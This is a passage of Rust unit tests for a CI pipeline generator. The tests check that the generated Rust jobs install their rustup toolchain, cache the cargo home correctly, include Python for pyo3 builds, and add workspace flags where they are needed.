    /// Every rust rule, with facts rich enough that each one emits its job
    fn all_rust_jobs() -> Vec<Job> {
        let facts = library_facts(
            "[package]\nname = \"a\"\nversion = \"0.1.0\"\nrust-version = \"1.74.0\"\n\n\
             [features]\nfoo = []\n",
        );
        let rules: Vec<Box<dyn Rule>> = vec![
            Box::new(RustTest::default()),
            Box::new(RustFmt),
            Box::new(RustClippy),
            Box::new(RustAudit),
            Box::new(RustDoc),
            Box::new(RustMsrv),
            Box::new(RustFeatureCombos),
            Box::new(RustMinimalVersions),
            Box::new(RustRelease),
        ];
        for rule in &rules {
            assert!(rule.detect(&facts), "{} should have detected", rule.id());
        }
        rules.iter().flat_map(|r| r.jobs(&facts)).collect()
    }

    /// The cargo home is only worth caching if cargo writes there: its
    /// default is `~/.cargo`, so without the env the backends archive a
    /// directory that never exists.
    #[test]
    fn test_cached_cargo_home_is_the_one_cargo_uses() {
        let jobs = all_rust_jobs();
        assert!(jobs.iter().any(|j| j.id == "rust-test"));
        for job in &jobs {
            let caches_cargo_home = job
                .cache
                .as_ref()
                .is_some_and(|c| c.paths.iter().any(|p| p == ".cargo-home/"));
            let moves_cargo_home = job
                .env
                .iter()
                .any(|(k, v)| k == "CARGO_HOME" && v == CARGO_HOME);
            assert_eq!(
                caches_cargo_home, moves_cargo_home,
                "{}: caching the cargo home and setting CARGO_HOME must go together",
                job.id
            );
        }
    }

    /// `.cargo/` holds the project's committed `config.toml`. A cache restore
    /// unpacks over the checkout, so caching that directory would replace
    /// the committed config with the previous run's copy on every run.
    #[test]
    fn test_cache_never_holds_the_project_cargo_config() {
        for job in all_rust_jobs() {
            for path in job.cache.iter().flat_map(|c| &c.paths) {
                assert!(
                    !path.trim_end_matches('/').eq(".cargo"),
                    "{}: caches the project's .cargo/ config directory",
                    job.id
                );
            }
            for (key, value) in &job.env {
                if key == "CARGO_HOME" {
                    assert_ne!(value.trim_end_matches('/'), ".cargo", "{}", job.id);
                }
            }
        }
    }

    /// GitLab refuses cache paths outside the project directory, so the IR
    /// may only ever name relative ones
    #[test]
    fn test_cache_paths_are_project_relative() {
        for job in all_rust_jobs() {
            for path in job.cache.iter().flat_map(|c| &c.paths) {
                assert!(
                    !path.starts_with('/'),
                    "{}: cache path {path} is outside the project directory",
                    job.id
                );
            }
        }
    }

    #[test]
    fn test_test_job_shape() {
        let jobs = RustTest::default().jobs(&ProjectFacts::default());
        assert_eq!(jobs[0].id, "rust-test");
        assert_eq!(jobs[0].image.as_deref(), Some(CIBOX_IMAGE));
        // rustup brings the toolchain the variable names; "stable" tracks
        // the current release
        assert_eq!(
            jobs[0].shell,
            Some(
                Shell::new(&["rustup", "pkg-config"])
                    .with_unoptimized_c()
                    .with_env("CIBOX_RUST_TOOLCHAIN", "stable")
            )
        );
        assert_eq!(
            jobs[0].steps,
            [
                Step::checkout(),
                Step::run(
                    "Install Rust",
                    "rustup set profile minimal && rustup default \"$CIBOX_RUST_TOOLCHAIN\""
                ),
                Step::run("Run tests", "cargo test --all-features"),
            ]
        );
        assert!(jobs[0].cache.is_some());
        assert!(!jobs[0].tags_only);
    }

    /// pyo3's build script fails with "no Python 3.x interpreter found"
    #[test]
    fn test_jobs_that_compile_pyo3_have_a_python() {
        const PYO3: &str = "[package]\nname = \"a\"\nversion = \"0.1.0\"\nrust-version = \"1.85\"\n\
                            [dependencies]\npyo3 = \"0.30\"\n";
        let mut facts = facts(PYO3);
        let versions = RustTest { versions: vec!["stable".to_string(), "1.85".to_string()] };
        let compile: [&dyn Rule; 9] = [
            &RustTest::default(),
            &versions,
            &RustClippy,
            &RustDoc,
            &RustMsrv,
            &RustFeatureCombos,
            &RustMinimalVersions,
            &RustBuild,
            &RustRelease,
        ];
        let assert_python = |facts: &ProjectFacts, python: &str| {
            for rule in compile {
                for shell in rule.jobs(facts)[0].clone().shells_mut() {
                    assert!(shell.packages.iter().any(|p| p == python), "{}: {shell:?}", rule.id());
                }
            }
        };
        assert_python(&facts, "python312");
        // The interpreter the Python jobs use
        facts.python = Some(crate::detection::PythonFacts {
            requires_python: Some(">=3.14".to_string()),
            ..Default::default()
        });
        assert_python(&facts, "python314");

        for rule in [&RustFmt as &dyn Rule, &RustAudit] {
            let shell = rule.jobs(&facts).remove(0).shell.unwrap();
            assert!(!shell.packages.iter().any(|p| p.starts_with("python")), "{}", rule.id());
        }
    }

    /// At a root that is a package too, cargo leaves the other members out:
    /// their failing tests would pass CI without having run
    #[test]
    fn test_jobs_cover_the_members_a_root_package_hides() {
        let commands = |cargo_toml: &str| -> Vec<String> {
            let facts = facts(cargo_toml);
            [
                RustTest::default().jobs(&facts),
                RustClippy.jobs(&facts),
                RustDoc.jobs(&facts),
            ]
            .iter()
            .map(|jobs| jobs[0].commands().last().unwrap().to_string())
            .collect()
        };
        let plain = [
            "cargo test --all-features",
            "cargo clippy --all-features -- -D warnings",
            "cargo doc --no-deps --all-features",
        ];
        let package = "[package]\nname = \"a\"\nversion = \"0.1.0\"\n";
        let workspace = "[workspace]\nmembers = [\"b\"]\n";

        assert_eq!(
            commands(&format!("{package}{workspace}")),
            [
                "cargo test --workspace --all-features",
                "cargo clippy --workspace --all-features -- -D warnings",
                "cargo doc --workspace --no-deps --all-features",
            ]
        );
        // No members, all of them by default, or the project's own choice
        assert_eq!(commands(package), plain);
        assert_eq!(commands(workspace), plain);
        assert_eq!(
            commands(&format!("{package}{workspace}default-members = [\".\"]\n")),
            plain
        );
    }

    /// The shell's rustup starts out with no toolchain at all, so every job
    /// downloads the one its shell names before the first cargo command. The
    /// minimal profile is rustc, cargo and the standard library: rustfmt and
    /// clippy are components the jobs running them have to ask for.
    ///
    /// The toolchain becomes rustup's default and is never forced with
    /// `RUSTUP_TOOLCHAIN`, which would override the rust-toolchain.toml of a
    /// project that pins its own.
    #[test]
    fn test_every_job_installs_its_toolchain_before_running_cargo() {
        let mut jobs = all_rust_jobs();
        jobs.extend(RustBuild.jobs(&ProjectFacts::default()));
        jobs.extend(
            RustTest {
                versions: vec!["1.85".to_string(), "nightly".to_string()],
            }
            .jobs(&ProjectFacts::default()),
        );
        assert_eq!(jobs.len(), 11);
        for mut job in jobs {
            let components = match job.id.as_str() {
                "rust-fmt" => " && rustup component add rustfmt",
                "rust-clippy" => " && rustup component add clippy",
                _ => "",
            };
            assert_eq!(job.steps[0], Step::checkout(), "{}", job.id);
            assert_eq!(
                job.steps[1],
                Step::run(
                    "Install Rust",
                    format!(
                        "rustup set profile minimal && rustup default \"$CIBOX_RUST_TOOLCHAIN\"{components}"
                    )
                ),
                "{}",
                job.id
            );
            let commands = job.commands();
            assert!(
                !commands[0].contains("cargo") && commands[1..].iter().any(|c| c.contains("cargo")),
                "{}: {commands:?}",
                job.id
            );
            assert!(
                !commands.iter().any(|c| c.contains("RUSTUP_TOOLCHAIN")),
                "{}: {commands:?}",
                job.id
            );

            // The step installs nothing unless the shell names a toolchain
            // and brings the rustup to download it with
            let id = job.id.clone();
            let mut shells = 0;
            for shell in job.shells_mut() {
                shells += 1;
                assert!(shell.packages.iter().any(|p| p == "rustup"), "{id}");
                assert!(
                    shell.env.iter().any(|(k, v)| k == "CIBOX_RUST_TOOLCHAIN" && !v.is_empty()),
                    "{id}"
                );
                assert!(!shell.env.iter().any(|(k, _)| k == "RUSTUP_TOOLCHAIN"), "{id}");
            }
            assert!(shells > 0, "{id}");
        }
    }

    /// A rust-toolchain.toml decides the toolchain of every job except the
    /// ones that name their own: rust-doc, which only works on a nightly, and
    /// rust-test with `versions` configured
    #[test]
    fn test_jobs_that_need_their_own_toolchain_override_a_pinned_one() {
        let default = install_toolchain(&[]);
        let forced = Step::run(
            "Install Rust",
            "rustup set profile minimal && rustup override set \"$CIBOX_RUST_TOOLCHAIN\"",
        );
        let versions = RustTest {
            versions: vec!["1.85".to_string(), "beta".to_string()],
        };
        for (channel, doc, matrix) in [
            (None, &default, &default),
            (Some("1.88"), &forced, &forced),
            (Some("nightly-2026-01-01"), &default, &forced),
        ] {
            let facts = ProjectFacts {
                rust: Some(crate::detection::RustFacts {
                    pinned_channel: channel.map(str::to_string),
                    ..Default::default()
                }),
                ..Default::default()
            };
            assert_eq!(&RustDoc.jobs(&facts)[0].steps[1], doc, "{channel:?}");
            assert_eq!(&versions.jobs(&facts)[0].steps[1], matrix, "{channel:?}");
            assert_eq!(RustTest::default().jobs(&facts)[0].steps[1], default, "{channel:?}");
            assert_eq!(RustBuild.jobs(&facts)[0].steps[1], default, "{channel:?}");
        }
    }

    /// Only a nightly rustfmt takes unstable options. A project that pins a
    /// release keeps formatting with it, options or not
    #[test]
    fn test_fmt_runs_on_nightly_for_unstable_options() {
        for (channel, toolchain, command) in [
            (None, "nightly", "default"),
            (Some("stable"), "nightly", "override set"),
            (Some("nightly-2026-01-01"), "nightly", "default"),
            (Some("1.88"), "stable", "default"),
        ] {
            let mut rust = crate::detection::RustFacts {
                pinned_channel: channel.map(str::to_string),
                ..Default::default()
            };
            let fmt = |rust: &crate::detection::RustFacts| {
                let facts = ProjectFacts { rust: Some(rust.clone()), ..Default::default() };
                RustFmt.jobs(&facts).remove(0)
            };
            assert_eq!(fmt(&rust).shell, Some(shell("stable")), "{channel:?}");
            assert_eq!(fmt(&rust).steps[1], install_toolchain(&["rustfmt"]), "{channel:?}");

            rust.formats_on_nightly = true;
            assert_eq!(fmt(&rust).shell, Some(shell(toolchain)), "{channel:?}");
            assert_eq!(
                fmt(&rust).steps[1],
                toolchain_step(command, &["rustfmt"]),
                "{channel:?}"
            );
        }
    }

    /// cargo-audit and cargo-hack are packages of the job's shell: no step
    /// downloads or compiles them
    #[test]
    fn test_audit_and_feature_combos_take_their_tool_from_the_shell() {
        let facts = ProjectFacts::default();
        for (job, tool, command) in [
            (RustAudit.jobs(&facts).remove(0), "cargo-audit", "cargo audit"),
            (
                RustFeatureCombos.jobs(&facts).remove(0),
                "cargo-hack",
                "cargo hack --feature-powerset --depth 2 check",
            ),
        ] {
            assert_eq!(
                job.shell,
                Some(
                    Shell::new(&["rustup", "pkg-config", tool])
                        .with_unoptimized_c()
                        .with_env("CIBOX_RUST_TOOLCHAIN", "stable")
                ),
                "{}",
                job.id
            );
            assert_eq!(
                job.commands(),
                [
                    "rustup set profile minimal && rustup default \"$CIBOX_RUST_TOOLCHAIN\"",
                    command
                ],
                "{}",
                job.id
            );
        }

        // The audit compiles nothing and keeps no installed binary in the
        // cargo home, so it caches nothing and leaves CARGO_HOME alone
        let audit = RustAudit.jobs(&facts).remove(0);
        assert_eq!(audit.cache, None);
        assert!(!audit.env.iter().any(|(key, _)| key == "CARGO_HOME"));
    }
}
